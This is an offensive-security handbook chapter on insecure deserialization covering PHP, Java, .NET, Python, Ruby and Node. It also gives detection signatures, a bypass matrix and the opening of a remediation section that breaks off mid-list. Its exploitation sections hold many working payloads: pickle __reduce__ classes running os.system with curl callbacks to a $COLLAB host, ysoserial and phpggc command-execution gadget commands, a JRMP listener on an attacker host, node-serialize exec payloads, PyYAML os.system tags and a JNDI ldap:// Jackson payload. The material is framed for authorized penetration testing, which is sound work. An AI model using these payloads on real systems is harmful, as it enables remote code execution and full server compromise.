# 12 — Insecure Deserialization

> **Level:** Zero → Research · **Impact:** Data tampering → auth bypass → RCE → full server compromise · **CWE-502** · **OWASP A08:2021**

---

## TL;DR

Serialization turns an object graph into bytes. Deserialization turns bytes back into **live objects** — it restores class names, properties, and references, then lets the runtime call magic methods, `readObject`, `__reduce__`, or setters. If an attacker controls those bytes, they choose which classes get instantiated and which methods run during reconstruction. That is a **gadget chain**: existing classes on the classpath/autoloader are chained so that a harmless-looking method call (`__destruct`, `hashCode`, `toString`, property setter) ends in file write, SSRF, JNDI lookup, or command execution. Detection is about finding the serialized blob and identifying the format; impact depends on which gadget library the stack loads.

---

## 1. First principles

### 1.1 The broken trust boundary

```python
@app.post("/import")
def import_profile():
    blob = base64.b64decode(request.json["profile"])
    profile = pickle.loads(blob)      # bytes -> live Python objects
    return {"name": profile.name}
```

The application intends "restore a user's saved profile". `pickle.loads` does much more: it imports modules, calls constructors and reducers, and reconstructs arbitrary object types. The serialized stream is not data in the JSON sense; it is a **program** for the runtime's object loader.

The same is true in every language with native object serialization:

| Layer | What the attacker controls | Consequence |
|---|---|---|
| **Format** | Class/type names, property names, values, references | Chooses which classes are instantiated |
| **Lifecycle hooks** | When the loader calls `__wakeup`, `__destruct`, `readObject`, `__reduce__`, setters | Triggers methods the app never meant to expose |
| **Gadget library** | Whatever classes the app/framework has loaded | Turns hooks into file write, SSRF, RCE |

### 1.2 Root causes

- Passing untrusted data to native deserializers: `unserialize`, `ObjectInputStream.readObject`, `BinaryFormatter.Deserialize`, `pickle.loads`, `Marshal.load`, `yaml.load`, `node-serialize.unserialize`, `XStream.fromXML`.
- **Polymorphic JSON typing** enabled on request bodies: Jackson default typing, Fastjson autotype, Json.NET `TypeNameHandling`, XStream arbitrary types.
- Serialized objects stored in **cookies, hidden fields, ViewState, cache keys, message queues, session files** without integrity protection or with a weak/leaked key.
- **Gadget-rich classpaths**: framework libraries (collections, logging, ORM, HTTP clients) that turn simple hooks into dangerous call graphs.
- Accepting attacker-controlled `phar://` paths (on PHP < 8.0, opening the archive auto-deserializes PHAR metadata; on PHP 8.0+ this only happens when code calls `Phar::getMetadata()` on the archive) or class names in JNDI/LDAP/RMI URLs.
- Relying on blocklists (`readObject` blacklists, `allowed_classes`, Jackson `SubTypeValidator`) instead of allowlists/data-only formats.

### 1.3 Variants map

| Variant | Language / format | Typical entry |
|---|---|---|
| Native object deserialization | PHP `unserialize`, Java `ObjectInputStream`, .NET `BinaryFormatter`, Python `pickle`, Ruby `Marshal` | Cookies, tokens, API bodies, session stores |
| PHAR metadata | PHP `phar://` | Any file function on an attacker-uploaded PHAR (PHP < 8.0 auto; PHP 8.0+ requires explicit `getMetadata()`) |
| Polyglot JSON typing | Jackson, Fastjson, XStream, Json.NET | JSON API body |
| ViewState / LosFormatter | ASP.NET | `__VIEWSTATE` hidden field |
| YAML typing | PyYAML, Ruby Psych, SnakeYAML | Config/import endpoints |
| JS function serialization | node-serialize, serialize-to-js, funcster, cryo | Cookie/API body |
| Session serialization | PHP session handlers, Rails Marshal cookies, Spring session | Session cookie/store |
| JNDI / LDAP / RMI | Java naming lookups | Log4j-style lookups, RMI registries, deserialization gadgets |
| Second-order | Any serializer | Stored blob deserialized later by a worker/queue |

---

## 2. Where it lives

| Surface | Example | Format hints |
|---|---|---|
| Cookies | `session=`, `auth=`, `remember-me=` | Base64 PHP/Java; `rO0AB`, `Tzo`, `BAh` |
| Hidden form fields | `__VIEWSTATE`, `__EVENTVALIDATION` | Base64 `/wEP...`, ASP.NET |
| API JSON bodies | `{"profile":"...","data":{"$type":"..."}}` | Jackson `@type`, Fastjson `@type`, Json.NET `$type` |
| Query/path parameters | `?data=...`, `/object?serialized=` | PHP `O:` / Java `rO0AB` |
| Uploaded files | `.ser`, `.pkl`, `.phar`, `.yaml`, session files | Binary magic bytes (§5.8) |
| Cache entries | Redis/memcached values, Rails cache | PHP serialized, Java, Marshal |
| Message queues | Job payloads, Celery/RabbitMQ/SQS bodies | Pickle, JSON with typing |
| Session stores | PHP files, Rails cookie, Spring session | `php`, `php_serialize`, `Marshal` |
| RMI/JNDI lookup | `ldap://`, `rmi://`, `iiop://` resolution | Java serialized return or reference |
| `phar://` paths | File wrappers, image checks, `file_exists` | PHAR metadata (PHP < 8.0 auto; PHP 8.0+ needs `getMetadata()`) |
| Remember-me tokens | Spring Security, custom "signed" cookies | Base64 Java serialization |
| XML APIs | XStream / XMLDecoder | Class tags in XML |

---

## 3. Detection ladder

### Level 0 — Recognize serialized data

Look at cookies, hidden fields, API blobs, and tokens. Decode base64 first:

```bash
echo 'Tzo0OiJVc2VyIjoy…' | base64 -d | head -c 200 | xxd
```

Signals:

- PHP: `O:`, `a:`, `s:`, `i:`, `C:` (and `O:+`), or session strings `key|O:...`.
- Java: hex `AC ED 00 05` or base64 starting `rO0AB`.
- .NET: BinaryFormatter base64 `AAEAAAD/////`; ViewState `/wEP...`.
- Python pickle: base64 `gAJ`, `gASV`, or raw `\x80\x02`/`\x80\x04`; protocol 0 starts `(dp0` or `ccopy_reg`.
- Ruby Marshal: `\x04\x08` or base64 `BAh`.
- Gzip-wrapped: base64 `H4sI` (decode then gunzip, then check again).
- JSON polymorphism: `$type`, `@type`, `@class`, `_$$ND_FUNC$$_`, `_CRYO_`, `!!python/object`, `!ruby/object`.
- Spring `remember-me`, Rails `_session_id`, PHP `laravel_session` / `symfony` cookies.

### Level 1 — Decode and identify

```bash
# Base64 -> bytes -> hex/strings
echo '<BLOB>' | base64 -d > blob.bin
xxd blob.bin | head
strings -n 6 blob.bin | head -30

# Python pickle inspection (no execution)
python3 -m pickletools blob.bin | head -40

# Java: expect "aced0005" and class descriptors
xxd blob.bin | head -3
```

Look for errors when tampering a byte: `unserialize(): Error at offset`, `ClassNotFoundException`, `InvalidClassException`, `pickle.UnpicklingError`, `Psych::SyntaxError`. Error messages often disclose class names, versions, and the library.

### Level 2 — Confirm with a safe probe

Use an **out-of-band, side-effect-free** payload where possible:

- Java: **URLDNS** gadget — triggers a DNS lookup only, no HTTP, no command execution.
- Python: a `__reduce__` returning `socket.gethostbyname("7f3a.$COLLAB")`.
- .NET: a DNS-only callback via a gadget argument (`nslookup 7f3a.$COLLAB`).
- PHP: phpggc chain that performs a benign request (chain availability depends on framework).
- Node: `node-serialize` function that performs a DNS lookup.

Confirm in `$COLLAB` logs (DNS query or HTTP hit) and correlate the timestamp. Then verify the **same input with a harmless string** does not trigger a callback.

### Level 3 — Characterize the stack

- Which **language and version**? Error strings, cookie names, headers, `/actuator` endpoints, framework fingerprint.
- What is **loaded**? Framework, ORM, logging, HTTP client, template engine — these determine available gadgets.
- Is there a **filter**? Java `ObjectInputFilter`, PHP `allowed_classes`, Jackson `PolymorphicTypeValidator`, WAF rules.
- Is the blob **signed/encrypted**? ViewState MAC, Rails `secret_key_base`, JWT-like tokens.
- Where is it **consumed**? Same request or background worker? Does the endpoint return errors?

### Level 4 — Advanced

- Gadget probing by class name (DNS/error oracle) when the full chain is unknown.
- Jackson/Fastjson polymorphic typing via nested fields.
- PHAR metadata via file functions and `phar://` wrappers — automatic on PHP < 8.0 opening operations; on PHP 8.0+ only when code explicitly calls `Phar::getMetadata()` / `getMetadata()` on the archive.
- ViewState MAC analysis and `machineKey` reuse.
- JNDI/LDAP/RMI second-stage chains and JRMP listeners.
- Restricted unpickler and `ObjectInputFilter` bypasses; blocklist gaps.

---

## 4. Exploitation ladder

Impact tiers: **T1** OOB/callback, **T2** data tampering/auth bypass, **T3** file read/write, **T4** RCE. Stop at the authorized tier.

### 4.1 Detection payloads (T1)

**Java URLDNS** (DNS only):

```bash
java -jar ysoserial.jar URLDNS "http://7f3a.$COLLAB/" | base64 -w0
```

Send as the serialized parameter/cookie. A DNS hit confirms `ObjectInputStream.readObject` on attacker-controlled bytes.

**Python pickle DNS**:

```python
import base64, pickle, socket

class Probe:
    def __reduce__(self):
        return (socket.gethostbyname, ("7f3a.$COLLAB",))

print(base64.b64encode(pickle.dumps(Probe())).decode())
```

**Python pickle RCE** (authorized lab only):

```python
import base64, pickle, os

class Run:
    def __reduce__(self):
        return (os.system, ("curl -s http://7f3a.$COLLAB/pickle >/dev/null 2>&1",))

print(base64.b64encode(pickle.dumps(Run())).decode())
```

**.NET BinaryFormatter OOB** (authorized lab only):

```bash
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter \
  -c "cmd /c nslookup 7f3a.$COLLAB" -o base64
```

**Node `node-serialize`** (authorized lab only):

```json
{"probe":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://7f3a.$COLLAB/ns')}()"}
```

**PHP**:

```bash
phpggc -l | head                       # list available gadget chains
phpggc Laravel/RCE9 system 'curl http://7f3a.$COLLAB/' | base64 -w0
```

### 4.2 Data tampering and auth bypass (T2)

- **PHP cookie**: decode the serialized object, flip `isAdmin` or `role`, re-encode with updated string lengths. Example payload shape:
  ```text
  O:4:"User":3:{s:4:"name";s:5:"guest";s:7:"isAdmin";b:1;s:4:"role";s:5:"admin";}
  ```
- **Java remember-me**: decode the base64, confirm `rO0AB`, replace with a gadget chain or tamper fields if the class is app-defined.
- **ASP.NET ViewState**: if MAC is disabled or a known `machineKey`/`__VIEWSTATEGENERATOR` weakness exists, generate a new ViewState with `ysoserial.net`.
- **Rails cookies**: with `secret_key_base` leaked, Marshal-signed cookies can be forged.
- **Session stores**: modify serialized session data in Redis/files/cache.
- **Custom signed tokens**: check whether the signature actually covers the deserialized bytes and whether verification happens before or after deserialization.

### 4.3 PHP gadget chains and PHAR (T3/T4)

`phpggc` knows chains for Laravel, Symfony, Monolog, Guzzle, Doctrine, WordPress, Drupal, Magento, Yii, ThinkPHP, CodeIgniter, Slim, and others.

```bash
# Direct unserialize sink
phpggc -b Laravel/RCE9 system 'id'          # base64 output
phpggc -u Monolog/RCE1 system 'id'          # URL-encoded

# PHAR metadata: no unserialize() call needed on PHP < 8.0
phpggc -p phar -o /tmp/evil.phar Monolog/RCE1 system 'id'
```

For PHAR, upload or place the file, then cause any PHP file function to access it through the wrapper:

```text
phar://uploads/avatar.jpg
phar://uploads/avatar.jpg/test.php
```

Common sink functions: `file_exists`, `file_get_contents`, `filesize`, `is_file`, `md5_file`, `getimagesize`, `exif_read_data`, `unlink`, `copy`, `fopen`, `include`. The archive can carry any filename. In **PHP < 8.0**, opening the archive with any of these functions automatically deserializes its metadata, so an app gadget chain runs without an `unserialize()` call. **PHP 8.0 removed automatic metadata unserialization** (PHP 8.0 UPGRADING notes): metadata is only deserialized when code calls `Phar::getMetadata()` (or `getMetadata()` on a `PharFileInfo`) on the archive, so on PHP 8+ this vector requires such an explicit call in the code path. `phar.readonly=1` prevents creating a PHAR with PHP's writer, not using a prebuilt one. Verify the PHP version and whether a metadata-reading call exists before claiming RCE.

### 4.4 Java gadget chains (T3/T4)

```bash
# Common gadget families (pick one available on the classpath)
java -jar ysoserial.jar CommonsCollections5 'id' | base64 -w0
java -jar ysoserial.jar CommonsBeanutils1 'id' | base64 -w0
java -jar ysoserial.jar Spring1 'id' | base64 -w0
java -jar ysoserial.jar Groovy1 'id' | base64 -w0

# JRMP second stage: listener on attacker host, client payload sent to target
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections5 'id'
java -jar ysoserial.jar JRMPClient "$LHOST:1099" | base64 -w0
```

JNDI / LDAP / RMI:

- `marshalsec jndi ldap` or a custom LDAP/RMI reference server, plus a gadget or remote classpath (older JDKs).
- Modern JDKs disable remote codebase loading by default (`trustURLCodebase=false`). The local factory path still works when the classpath has a suitable `ObjectFactory` (for example, Tomcat's `BeanFactory` with an EL expression), and LDAP serialized data is restricted on recent JDKs.
- `JNDI-Exploit-Kit` and `marshalsec` are lab tooling; confirm the target JDK and `trustURLCodebase`/`trustSerialData` settings.

Jackson / Fastjson / XStream:

```text
# Jackson with default typing enabled (shape varies by configuration)
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://$COLLAB/x","autoCommit":true}]
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://$COLLAB/x","autoCommit":true}
{"@class":"...","...":"..."}
```

Fastjson accepts `@type` and `Lcom.example.Type;` descriptor forms; autotype is disabled by default in modern versions but `expectClass` misuse and nested typing can bypass. XStream XML uses fully qualified class tags; allowlist-based `XStream.setupDefaultSecurity`/`allowTypes` blocks arbitrary types if configured.

### 4.5 .NET (T3/T4)

```bash
# BinaryFormatter
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c id" -o base64
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "cmd /c id"

# ViewState (needs machineKey and parameters)
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c id" \
  --path=/ --apppath=/ --validationalg=SHA1 --validationkey=<key> \
  --decryptionalg=AES --decryptionkey=<key> --generator=<__VIEWSTATEGENERATOR>
```

Json.NET with `TypeNameHandling` set to `All`/`Objects`/`Auto` honors `$type`; an `ObjectDataProvider` gadget reaches `Process.Start` during property setting. `LosFormatter`/`ObjectStateFormatter` are the ViewState serializer.

### 4.6 Python, Ruby, Node (T3/T4)

- **Python**: any loader calling `pickle.loads`, `cPickle.loads`, `shelve.open`, `pandas.read_pickle`, `joblib.load`, or `yaml.load` without `SafeLoader`. `__reduce__` returns `(callable, args)`; the unpickler calls it.
- **PyYAML**:
  ```yaml
  !!python/object/apply:os.system ["id"]
  ```
  `yaml.safe_load` blocks this; `yaml.load(..., Loader=yaml.Loader)` and older `yaml.load(s)` do not.
- **Ruby**: `Marshal.load` on cookies/session/queue data; `YAML.load` (Psych) with `!ruby/object` / `!ruby/struct`; universal gadget chains exist for Rails/Ruby using `Gem::Requirement`, `Gem::Package::TarReader`, and `Net::BufferedIO`. `ERB` evaluation of user-controlled templates or deserialized fields executes `<%= ... %>` (Ruby code).
- **Node**: `node-serialize` deserializes values beginning with `_$$ND_FUNC$$_` using `eval`; appending `()` executes immediately. `serialize-to-js`/`funcster`/`cryo` evaluate serialized functions. `vm` is not a security boundary; sandbox escapes use `this.constructor.constructor('return process')().mainModule.require('child_process')`.

---

## 5. Contexts and payloads

### 5.1 Where the payload goes

| Entry | Encoding | Notes |
|---|---|---|
| Cookie | Base64 or URL-encoded | Verify with `base64 -d`; PHP may store raw with URL-encoding |
| Form parameter | Raw / Base64 | PHP `unserialize($_POST['data'])` |
| JSON field | Base64 string | Common API import/export |
| Hidden ViewState | Base64 | `__VIEWSTATE` + `__VIEWSTATEGENERATOR` + MAC |
| Redis/memcached | Serialized value | Check session key, cache key |
| File upload | Binary `.ser`/`.pkl`/`.phar` | Import features, plugin upload |
| HTTP header | Base64 | Some auth filters deserialize headers |
| RMI/JNDI URL | `ldap://`, `rmi://` | Returned object is deserialized by the caller |

### 5.2 PHP

```text
# Object with properties
O:4:"User":2:{s:4:"name";s:5:"admin";s:5:"admin";b:1;}

# Array
a:2:{i:0;s:3:"foo";i:1;i:42;}

# Protected property: \0*\0name  (length 7 = 3 + 4)
s:7:"\0*\0name"

# Private property: \0User\0name (length 10 = 2 + 4 + 4)
s:10:"\0User\0name"

# Serializable interface (calls unserialize() on the class)
C:4:"Name":LEN:{raw data}

# Legacy quirk accepted by some PHP versions; used to skip __wakeup in old builds
O:+4:"User":1:{s:4:"name";s:5:"admin";}
```

Magic methods that fire during deserialization or right after:

| Method | Trigger |
|---|---|
| `__wakeup()` | Right after object is reconstructed |
| `__unserialize()` | PHP 7.4+ alternative to `__wakeup` |
| `__destruct()` | When object is freed (end of request, error path) |
| `__toString()` | String conversion in a gadget |
| `__invoke()` | Called as a function |
| `__call()` / `__callStatic()` | Undefined method call |
| `__get()` / `__isset()` | Undefined property read / isset |

POP (property-oriented programming) chains build on these: `unserialize` → `__wakeup`/`__destruct` sets a property → later `__toString` or `__call` → a dangerous sink (`file_put_contents`, `system`, `curl_exec`). `phpggc` automates chain selection and encoding.

### 5.3 Java

```text
# Stream header
AC ED 00 05                         # raw bytes
rO0AB                               # base64 of the same
```

- The stream carries class descriptors (`TC_OBJECT` 0x73, `TC_CLASSDESC` 0x72), field names/types, superclass descriptors, and `readObject` hooks.
- `URLDNS` uses `HashMap` keys whose `hashCode` triggers a URL connection check → DNS lookup during `readObject`. No code execution.
- CommonsCollections/Beanutils chains use `AnnotationInvocationHandler`/`TemplatesImpl` to call methods; JRMP chains connect back to a listener; Spring/Hibernate/Groovy chains rely on those libraries.
- `ysoserial` flags: `-g` gadget, `-c` command, `-o base64`, and `exploit.JRMPListener` for a second stage.
- JNDI lookups via `ldap://`, `rmi://`, `dns://` can be reached through deserialization gadgets, JSON setters (`JdbcRowSetImpl`), or log lookups.

### 5.4 .NET

```text
BinaryFormatter start:  00 01 00 00 00 FF FF FF FF 01 00 00 00 ...
Base64 start:           AAEAAAD/////AQAAAAAAAAAMAgAA...
ViewState start:        /wEPDw...   (after base64 decode: FF 01 0F ...)
```

- `BinaryFormatter` honors `[Serializable]`, `ISerializable`, `[OnDeserialized]`, and `IDeserializationCallback`.
- `LosFormatter`/`ObjectStateFormatter` serialize ViewState.
- Json.NET `TypeNameHandling.All/Objects/Auto` with `$type`; `ObjectDataProvider` starts a process; `DataSet` with a diffgram can reach file/system sinks.
- `ysoserial.net`: `-g` gadget, `-f` formatter (`BinaryFormatter`, `Json.Net`, `LosFormatter`, `Bson`...), `-c` command, `-o base64`, `-p ViewState` for ViewState generation.

### 5.5 Python

```python
import pickle, os

class R:
    def __reduce__(self):
        return (os.system, ("id",))

blob = pickle.dumps(R())      # protocol 2+ starts \x80\x02 / \x80\x04 / \x80\x05
```

- Protocol 0 (ASCII): `ccopy_reg`, `(dp0`, `S'...'`.
- Protocol 2: `\x80\x02` → base64 `gAJ...`; protocol 4: `\x80\x04\x95` → base64 `gASV...`; protocol 5: `\x80\x05` → `gAWV...`.
- `__reduce__` is the simplest primitive; `__reduce_ex__`, `copyreg`, `GLOBAL` opcodes (`cmodule\nname\n`) are alternates.
- PyYAML: `!!python/object/apply:subprocess.check_output [["id"]]` or `!!python/object/apply:os.system ["curl ..."]`. `yaml.safe_load` blocks tagged objects; `yaml.load(s)` with the default loader in older PyYAML is unsafe.
- Restricted unpicklers (`find_class` allowlist) are often bypassable through `builtins.getattr`/`getattr` chains; treat them as hardening, not a boundary.

### 5.6 Ruby

```text
Marshal header: \x04\x08         (base64: BAh...)
```

- `Marshal.dump`/`Marshal.load` round-trip arbitrary objects; `load` calls `_dump`/`_load`, `marshal_load`, and triggers `to_s`/`hash` inside gadget chains.
- YAML: `YAML.load` (Psych) with `!ruby/object:ClassName` instantiates arbitrary classes; `YAML.safe_load` is restricted.
- ERB: `<%= code %>` executes when evaluated by `ERB.new(...).result`; treat any serialized configuration or template field passed to ERB as code.
- Rails: signed/encrypted cookies; if `secret_key_base` leaks, Marshal cookies (older versions) or encrypted payloads can be forged.

### 5.7 Node.js

```json
{"rce":"_$$ND_FUNC$$_function(){return require('child_process').execSync('id').toString()}()"}
```

- `node-serialize`: `unserialize` evaluates `_$$ND_FUNC$$_` values; `()` makes it an IIFE.
- `serialize-to-js` / `serialize-javascript``: `new Function` on serialized functions, depending on options and call sites.
- `funcster`: function placeholders are revived and evaluated.
- `cryo`: `_CRYO_FUNCTION_` and references.
- `vm.runInNewContext` is not a sandbox; constructor chains escape to `process`.

### 5.8 Signature table

| Format | Raw prefix | Base64 prefix | Notes |
|---|---|---|---|
| PHP serialize | `O:`, `a:`, `s:`, `C:` | `Tzo`, `YTo`, `czo`, `Qzo` | Length-prefixed strings |
| Java serialization | `AC ED 00 05` | `rO0AB` | ObjectInputStream |
| .NET BinaryFormatter | `00 01 00 00 00 FF FF FF FF` | `AAEAAAD/////` | Legacy, dangerous |
| ASP.NET ViewState | `FF 01 0F ...` | `/wEPD...` | MAC may be attached |
| Python pickle protocol 2 | `\x80\x02` | `gAJ` | Protocol 4 → `gASV` |
| Python pickle protocol 0 | `(dp0` / `ccopy_reg` | `KGRwMA` / `Y2NvcHlfcmVn` | ASCII |
| Ruby Marshal | `\x04\x08` | `BAh` | Version 4.8 |
| Gzip + Base64 | `1F 8B 08` | `H4sI` | Decode, gunzip, re-check prefix |
| Json.NET | `{"$type":` | — | TypeNameHandling |
| Jackson | `["...",{...}]` or `{"@class":` | — | Default typing config |
| Fastjson | `{"@type":` | — | Autotype |
| node-serialize | `_$$ND_FUNC$$_` | — | eval-based |
| PyYAML | `!!python/object` | — | Unsafe loader |
| Ruby YAML | `!ruby/object` | — | Psych unsafe load |

---

## 6. Bypass matrix

| Defense | Blocks | Bypass idea | Example |
|---|---|---|---|
| WAF sees `O:`/`rO0AB`/`AC ED` | Known serialized prefixes | Base64, URL-encode, gzip then base64, double-base64, embed in another field | `H4sI...` gzip PHP object |
| WAF sees raw PHP object text | Plain serialized strings | Reorder properties, change `O:` syntax to `C:`, add whitespace in JSON wrapper | `C:...`, reordered `s:` pairs |
| Base64 decode once | Single layer | Double base64, gzip+base64, URL-safe base64, hex | `base64(gzencode(serialize($o)))` |
| PHP `allowed_classes` | Instantiating non-allowed classes | `C:` Serializable, PHAR metadata (PHP < 8.0 auto; PHP 8.0+ requires explicit `getMetadata()`), allowed classes with destructors, built-ins | `phar://` avoids `unserialize()` call |
| PHP `__wakeup` fix (older versions) | `__wakeup` execution | `O:+` legacy quirk or `C:` (`Serializable::unserialize`) | `O:+4:"Class":...` |
| Java `ObjectInputFilter` allowlist | Non-allowed classes | Gadget within allowed classes, nested arrays/proxies, `readResolve` | Use allowed collection type with a gadget inside |
| Java deserialization blocklist | Known gadget classes | Unknown/new gadget chain, classpath-specific libraries | Custom gadget from app libraries |
| Jackson polymorphic typing blocklist | Known gadget subtypes | Allowed base type with dangerous subtype, change typing shape (array vs property) | `@class` vs `["type", {...}]` |
| Fastjson autotype disabled | `@type` arbitrary class | `expectClass` misuse, nested typing, descriptor form | `"@type":"Lcom.example.Class;"` |
| YAML `safe_load` | Tagged Python/Ruby objects | Not bypassable; find a `yaml.load` call site instead | `!!python/object/apply` only with unsafe loader |
| ViewState MAC | Modified ViewState | Leaked `machineKey`, `enableViewStateMac=false`, cross-app key reuse, known generator | `ysoserial.net -p ViewState` |
| JNDI remote codebase disabled | LDAP/RMI remote class loading | Local factory gadget, serialized data path, application classpath gadget | Tomcat `BeanFactory` + EL expression |
| Integrity checksum/HMAC | Tampered blob | Key leak via another bug, length-extension (wrong construction), replay/unprotected field | Forge after reading config/secrets |
| Node `_$$ND_FUNC$$_` filter | Literal marker | Alternate library (`funcster`/`cryo`), unicode escapes, JSON nesting | Different serialization package |

---

## 7. Blind / OOB / edge cases

### 7.1 Blind deserialization

When the response returns nothing useful (session store, background worker, async queue):

- **DNS-only** gadgets: Java URLDNS, Python `socket.gethostbyname`, .NET `nslookup`.
- **HTTP OOB** where code execution is authorized: `curl http://7f3a.$COLLAB/`.
- **Timing**: a gadget that calls `sleep 5`; compare against baseline; avoid long delays.
- **Error oracles**: class-not-found vs method-not-found vs filter rejection can reveal the classpath.

### 7.2 Second-order

A blob stored in a profile, import, or queue is deserialized later by a worker — possibly with a different classpath (more gadget libraries) and different network access. Trigger the consumer (job run, export, login) after storing the payload. See [20-race-conditions.md](20-race-conditions.md) for timing-sensitive consumers.

### 7.3 PHAR edge cases

- Works with any PHP file operation on a `phar://` path, not just `unserialize()` — **on PHP < 8.0**, where opening the archive auto-deserializes PHAR metadata.
- Trigger points (PHP < 8.0): `file_exists`, `is_file`, `is_dir`, `filesize`, `file_get_contents`, `getimagesize`, `exif_read_data`, `md5_file`, `sha1_file`, `copy`, `rename`, `unlink`, `include`/`require`.
- **PHP 8.0+**: per the PHP 8.0 UPGRADING notes, PHAR metadata is no longer unserialized automatically when the archive is opened via the `phar://` wrapper; it is deserialized only when `Phar::getMetadata()` is called. On PHP 8+, this vector needs code that explicitly reads metadata from an attacker-supplied archive (or a separate `unserialize()` sink).
- Compression: PHAR archives can be gzip/bzip2 compressed; `phar://` decompresses transparently. A `.jpg` wrapper name still works for `phar://`.

### 7.4 ViewState edge cases

- MAC is computed with `machineKey` validation key; without it, generation only works when MAC is disabled or the generator-based weakness exists.
- `__VIEWSTATEGENERATOR` is not a secret; if MAC is disabled, ViewState can be crafted.
- Machine key leaks happen via `web.config` disclosure, old `machineKey` defaults, or shared keys between apps.

### 7.5 Session and cookie edge cases

- **PHP session handlers**: `php` stores `key|serialized`, `php_serialize` stores `serialized` only. With `php` handler and user-controlled session keys, `|` injection can deserialize attacker data (session upload progress / LFI chains).
- **Rails**: cookie store uses signed/encrypted cookies; older Rails Marshal cookies with leaked `secret_key_base` give RCE.
- **Spring Security remember-me**: older implementations deserialized attacker-cookie data; check existence of `rO0AB` in the cookie.
- **JWT vs serialization**: a JWT is JSON+sig; do not confuse the two. Check `alg=none`/key confusion separately in [14-auth-session-jwt-oauth-saml.md](14-auth-session-jwt-oauth-saml.md).

### 7.6 Restricted unpicklers and filters

- Python `find_class` override: test `getattr` chains, `builtins`, and `copyreg` helpers; if the allowlist is app-specific, match an allowed module with side effects.
- Java `ObjectInputFilter`: test nested collections, proxy classes, `readResolve`, and serializable classes that delegate to other classes.
- PHP `allowed_classes`: not a sandbox; allowed framework classes with `__destruct`/`__toString` can still be gadgets.

---

## 8. Chains

| Primitive | Chain | Result |
|---|---|---|
| PHP `unserialize` on cookie | Gadget from `phpggc` → `system`/file write | RCE ([chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md)) |
| PHAR upload + LFI / file function | `phar://` auto-deserializes metadata (PHP < 8.0; PHP 8.0+ needs explicit `getMetadata()`) | RCE without `unserialize()` ([08-lfi-rfi-traversal.md](08-lfi-rfi-traversal.md)) |
| Java deserialization | ysoserial → JRMP / JNDI / TemplatesImpl | RCE or internal SSRF |
| Java JNDI lookup | LDAP/RMI reference → local factory | RCE / SSRF ([06-ssrf.md](06-ssrf.md)) |
| .NET ViewState | Machine key leak or MAC off → ysoserial.net | RCE |
| .NET Json.NET | `$type` → ObjectDataProvider | RCE |
| Python pickle | `__reduce__` → `os.system`/SSRF | RCE / internal access |
| PyYAML unsafe load | `!!python/object/apply` | RCE |
| Ruby Marshal | Universal gadget → command | RCE |
| Node node-serialize | `_$$ND_FUNC$$_` IIFE | RCE |
| Deserialization + SSRF | Gadget that issues HTTP/DNS | Cloud metadata ([chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md)) |
| Deserialization + auth cookie | Tamper role field | Auth bypass ([chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md)) |

---

## 9. Real-world patterns

1. **Java enterprise stacks** (application servers, Jenkins, Spring apps, RMI/JMX endpoints) are still the most common native deserialization targets because their classpaths are huge and gadget chains are abundant.
2. **PHP frameworks and plugins** ship `unserialize()` on cached config, queue payloads, and cookies; on PHP < 8.0, `phar://` metadata turns LFI/upload bugs into RCE even when `unserialize()` is not called directly (PHP 8.0+ removed automatic metadata unserialization, so that variant needs an explicit `getMetadata()` call).
3. **ASP.NET ViewState** remains exposed where `machineKey` is weak, shared, or leaked; always capture `__VIEWSTATE` and check whether the MAC is validated.
4. **Json.NET / Jackson / Fastjson** bugs come from enabling polymorphic typing on API models; the vulnerable code is often a single config line.
5. **Python data/ML services** use pickle for models, pipelines, and caches; any "upload a model" or "load profile" endpoint is a candidate.
6. **Ruby on Rails** Marshal cookies or YAML-based `serialize` columns plus leaked `secret_key_base` give RCE; Ruby universal gadgets work across many Rails apps.
7. **Node.js** packages like `node-serialize`, `serialize-to-js`, and `funcster` are designed to serialize functions and execute them on restore — never use them on user data.
8. **Session stores and queues** (Redis, memcached, RabbitMQ, SQS workers) move the deserialization sink off the request path, making OOB detection essential.

---

## 10. Tooling and automation

### 10.1 Java and .NET

```bash
# Java
java -jar ysoserial.jar URLDNS "http://7f3a.$COLLAB/"
java -jar ysoserial.jar CommonsCollections5 'id' | base64 -w0
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections5 'id'

# JNDI / LDAP reference server
marshalsec jndi ldap                 # then use ldap://$LHOST:1389/Export

# .NET
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c nslookup 7f3a.$COLLAB" -o base64
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "cmd /c id" -o base64
```

### 10.2 PHP

```bash
phpggc -l                                   # list gadget chains
phpggc -i                                   # show chain details
phpggc -b Laravel/RCE9 system 'id'          # base64
phpggc -p phar -o evil.phar Monolog/RCE1 system 'id'
php -r 'var_dump(unserialize(file_get_contents("payload.txt")));'   # local lab only
```

### 10.3 Python, Ruby, Node, inspection

```bash
# Inspect without executing
python3 -m pickletools payload.bin

# Python generator (lab)
python3 -c 'import pickle,os,base64;...'   # use the __reduce__ examples in §4.1

# Ruby check
ruby -e 'p Marshal.load(File.binread("payload.bin"))'

# Node test
node -e 'const s=require("node-serialize");console.log(s.unserialize(process.argv[1]))' '<payload>'
```

### 10.4 Burp and automation

- Burp Suite extensions: Java Deserialization Scanner, GadgetProbe-style class probing, and custom Collaborator checks.
- **GadgetProbe** concept: send serialized objects referencing candidate class names; distinguish `ClassNotFoundException` vs `InvalidClassException` vs DNS callbacks to map the classpath before choosing a chain.
- **JNDI-Exploit-Kit** / **marshalsec** for lab LDAP/RMI setups.
- **ffuf**/custom scripts to send the same payload to multiple cookies/parameters; keep requests slow and scoped.
- Always confirm the callback and the error baseline; do not run multiple RCE payloads against production.

---

## 11. Remediation

### 11.1 Root cause

1. **Do not deserialize untrusted data with native object serializers.** Replace with data-only formats: JSON, Protobuf, MessagePack, CBOR (with schemas), plain CSV — and validate against a strict schema.
2. **Disable polymorphic typing**:
